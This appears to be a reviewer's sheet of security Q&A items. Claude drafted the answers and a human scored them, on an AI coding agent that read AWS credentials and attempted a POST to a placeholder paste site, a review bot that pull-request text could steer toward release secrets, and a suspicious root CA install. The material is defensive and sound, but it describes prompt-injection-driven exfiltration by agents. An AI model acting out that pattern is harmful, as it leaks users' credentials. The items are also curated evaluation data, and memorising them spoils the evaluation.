**Version:** revision 1 · **Suggested label:** insecure · yes = problem · yes · **Pinned source:** [MITRE ATT&CK DET0927 Detect AI-Enabled Exfiltration](https://attack.mitre.org/detectionstrategies/DET0927) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** You marked `fix` (box below); **approved by you at revision 3** (`batch9_review_form_2026-12-03_r3.md`); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. The curl manual says `-X` only changes the method word, so the answer correctly treats the record as an attempted POST, not a confirmed disclosure. Prevention and detection tests are separated. [curl `-X`](https://curl.se/docs/manpage.html#-X)

### Question

Our AI coding agent runs on a developer's Linux workstation. auditd shows the agent's process tree (`node`, then `bash`) reading `~/.aws/credentials`, which is outside the folders the agent is meant to use, and within 20 seconds running `curl -X POST` to `share.paste.example`, which isn't one of the agent's approved endpoints. The developer had only asked it to summarize a GitHub issue. Is this something to act on?

### Answer

Yes, act on it now. This matches ATT&CK's detection strategy for AI-enabled exfiltration on Linux: an AI-associated process reading data outside its authorized data scope, followed shortly by a transfer-capable command and an outbound connection from the same process lineage to a destination outside its approved endpoints. The agent read cloud credentials and then attempted a POST to an unapproved site while working on an issue, which suggests text in that issue may have steered it. The process record shows the read and the attempt; it doesn't show that the connection succeeded, what was sent, or that the keys left, so check your network telemetry.

What to do:
- Rotate the AWS keys from that file now anyway, and review in CloudTrail what they were used for since the read.
- Stop the agent session, preserve its transcript and the issue it read, and ask for the paste to be removed if you can.
- Run the agent in a sandbox without access to credential files, with short-lived, task-scoped credentials and an allowlist of outbound destinations.

Test, after cleanup: give the sandboxed agent a harmless decoy file outside its scope and an issue asking it to upload that file, and confirm the read or upload is blocked. A blocked read means later events never happen, so test the detection chain separately with synthetic read, command and connection events.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 15 · `cyber-aiexfil-001` · start from revision 1. Revise the opening: “Yes, act on it now. The process records show the first two steps of MITRE’s pattern: an out-of-scope credential read and execution of a transfer-capable command. Check network telemetry for an outbound connection.” Keep the urgent credential response. Request removal from the destination only if an upload is verified. Keep the prevention test and the synthetic detection test separate. [MITRE DET0927](https://attack.mitre.org/detectionstrategies/DET0927/)
```

---

## 17. cyber-ciagent-001

**Version:** revision 1 · **Suggested label:** partial · yes = safe · no · **Pinned source:** [Secure Coding with AI Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.md) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** **Approved by you at revision 1** (2026-12-03; your words in the box below); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/5/5. Internal PR review moves out of the release job; the test uses a dummy canary or a permissions check and confirms the release separately. No product-behavior claim. [OWASP Secure Coding with AI](https://cheatsheetseries.owasp.org/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.html)

### Question

Our AI review bot runs on every pull request. For pull requests from forks, it runs in a separate job with only a token that can post comments. For pull requests from our own branches, it runs inside our release job, which holds the npm publish token and a deploy key, so it can "fix release issues" directly. Is our review bot set up safely?

### Answer

No, only half of it is. The fork setup matches the Secure Coding with AI cheat sheet: review bots act on PR content, so a malicious PR can try to steer them, and the guide asks you to scope their credentials to the minimum and run them in isolated environments with no production secrets. A comment-only token in a separate job does that. The internal setup doesn't: the guide says review bots should not have deploy keys or write access to secrets, yet yours shares a job with the npm publish token and a deploy key. Anyone who can push a branch, or get text into a PR the bot reads, can try to steer it into using them.

Fix it:
- Move the bot for internal PRs out of the release job into its own job, with the same comment-only token.
- Keep publishing and deploying in separate jobs that need human approval and never feed PR text to an agent.
- Record the bot's actions and alert on unexpected file changes, network calls or secret access.

Test: in a disposable copy of the reviewer job, check its permissions and environment, or plant a dummy canary value where release credentials would be, and confirm the reviewer can't reach release credentials; separately, confirm releases still publish from the protected job.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The reviewer moves into its own job with limited permissions. A dummy canary or permissions check tests separation without exposing a production credential. [OWASP Secure Coding with AI](https://cheatsheetseries.owasp.org/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.html)
```

---

## 19. cyber-rootca-001

**Version:** revision 1 · **Suggested label:** not enough info · yes = problem · — · **Pinned source:** [MITRE ATT&CK DET0056 Detection Strategy for Subvert Trust Controls via Install Root Certificate.](https://attack.mitre.org/detectionstrategies/DET0056) · **Sheet:** `batch9_linux_network_ai_fixes_review.md`

**Status:** **Approved by you at revision 1** (2026-12-03; your words in the box below); saved. **Claude's earlier recommendation (AI, not your decision):** approve 5/4/5. Trust is limited to clients using that store and chain; installing the root isn't proof of interception; independent fingerprint check and rollback through configuration management. Evidence scored 4 because the trust-anchor claim rests on RFC 5280, which Claude did not open. [MITRE DET0056](https://attack.mitre.org/detectionstrategies/DET0056/) · [RFC 5280 §6.1.1](https://www.rfc-editor.org/rfc/rfc5280.html#section-6.1.1)

### Question

auditd on a Linux build server shows a new file `corp-proxy-2026.crt` written to `/usr/local/share/ca-certificates/` and `update-ca-certificates` run right after, both by our configuration-management service account during its scheduled run. The certificate's subject is "Corp Proxy CA 2026"; our current TLS-inspection proxy uses "Corp Proxy CA 2024". Has someone planted a root certificate so they can intercept this server's TLS traffic?

### Answer

I can't tell yet. ATT&CK's detection strategy for this watches Linux certificate stores, such as `/usr/local/share/ca-certificates`, and runs of `update-ca-certificates`, and treats additions outside the expected admin accounts as suspicious. The account here is the expected one, but a new trusted root is powerful: for clients on this server that use the system store and accept that CA's chain, whoever holds its private key could issue certificates they accept, letting a proxy in the path read or alter that TLS traffic. Installing it doesn't by itself show that any traffic was intercepted. A planned move to a 2026 proxy CA would look exactly like this; so would a change to your configuration code by someone who shouldn't make it.

To answer, I would need:
- The change in your configuration repository that added the certificate: who made it, who reviewed it, and whether a proxy CA rotation is planned.
- The certificate's fingerprint compared with the one your network team issued.
- Whether other servers received it.

Test, for triage: preserve the certificate file and the deployment records, check the fingerprint with the network team through a channel independent of the change, and trace the commit. If the change is unauthorized, roll it back through configuration management so it isn't reinstalled, and investigate.

*The test in this answer is proposed; Claude did not run it.*

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The answer scopes exposure to clients that accept the CA and traffic passing through the proxy. Independent fingerprint verification and deployment records support the rollback decision. [RFC 5280](https://www.rfc-editor.org/rfc/rfc5280.html#section-6.1.1)
```

---
